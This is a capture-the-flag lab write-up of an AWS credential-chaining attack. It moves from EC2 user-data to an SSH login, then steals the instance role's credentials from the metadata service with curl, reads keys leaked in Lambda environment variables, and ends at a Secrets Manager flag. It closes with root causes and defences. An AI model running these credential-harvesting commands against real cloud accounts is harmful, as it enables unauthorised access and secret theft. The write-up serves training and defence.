# Data Secrets (Medium) - AWS credential chaining to Secrets Manager

**HackSmarter lab:** https://www.hacksmarter.org/courses/30e7f465-e589-4d44-86eb-4d3fb17e1f5f/take

> **Chain:** a low-privileged key -> EC2 user-data leaks SSH creds -> SSH to the box -> its instance role (read from IMDS) can read Lambda -> a Lambda's environment variables leak a second user's keys -> that user reads the flag from Secrets Manager. The lesson the lab repeats: at every new identity, check what it can reach, then pivot.
> No VM / no VPN - you get an access key + secret. Per-deployment values (flag, account id, keys, IPs, passwords) are redacted.

## Hop 0 - the start user

```
$ aws sts get-caller-identity
Arn: arn:aws:iam::<acct>:user/cg-start-user
```

It has no IAM read at all (cannot even list itself), so probe one cheap read per service. Only **EC2 describe** answers.

## Hop 1 - EC2 user-data leaks SSH creds

```
$ aws ec2 describe-instances         # -> cg-sensitive-ec2, running, public IP <ip>
$ aws ec2 describe-instance-attribute --instance-id <id> --attribute userData \
    --query UserData.Value --output text | base64 -d
...
echo "ec2-user:<ssh-pass>" | chpasswd
sed -i 's/PasswordAuthentication no/PasswordAuthentication yes/' /etc/ssh/sshd_config
```

So the instance was bootstrapped with SSH password auth enabled and a known `ec2-user` password. It also carries an instance profile (role `cg-ec2-role`).

## Hop 2 - SSH in, take the instance role from IMDS

```
$ ssh ec2-user@<ip>          # password recovered from user-data
$ TOKEN=$(curl -sX PUT http://169.254.169.254/latest/api/token \
    -H 'X-aws-ec2-metadata-token-ttl-seconds:300')
$ curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
    http://169.254.169.254/latest/meta-data/iam/security-credentials/cg-ec2-role
# -> temporary AccessKeyId / SecretAccessKey / Token for the instance role
```

## Hop 3 - the instance role can read Lambda, whose env leaks the next user

Export the role's temporary creds (with the session token), then:

```
$ aws lambda list-functions
$ aws lambda get-function --function-name cg-lambda-function
# Environment.Variables: DB_USER_ACCESS_KEY=AKIA..., DB_USER_SECRET_KEY=...
```

Long-term keys for a `cg-lambda-user`, sitting in plaintext in the function's environment.

## Hop 4 - that user reads the flag from Secrets Manager

```
$ aws secretsmanager list-secrets        # -> cg-final-flag
$ aws secretsmanager get-secret-value --secret-id cg-final-flag
# SecretString: {"flag": "<redacted - per-deployment>"}
```

## Why it works / root cause

- **Secrets in EC2 user-data** are readable by anyone with `ec2:DescribeInstanceAttribute`; user-data is a bootstrap script, not a secret store.
- **IMDS returns the instance's role.** Any shell on the box (here reached with the leaked SSH password) yields that role's temporary credentials. IMDSv2 defends against SSRF, not against an interactive shell.
- **Plaintext keys in Lambda environment variables** are exposed to anyone who can `lambda:GetFunction`.
- Each identity in the chain held exactly one more reach than the previous one, which is what lets a near-powerless key end at the flag.

## Defence

- Never place credentials in user-data, Lambda environment variables, or instance metadata. Use Secrets Manager / SSM Parameter Store with a `GetSecretValue` permission narrowed to a single secret ARN.
- Disable SSH password authentication; prefer SSM Session Manager over an inbound SSH port.
- Keep `ec2:DescribeInstanceAttribute`, `lambda:GetFunction`, and the `secretsmanager` read actions least-privilege, and alert when one principal enumerates across several services in quick succession.
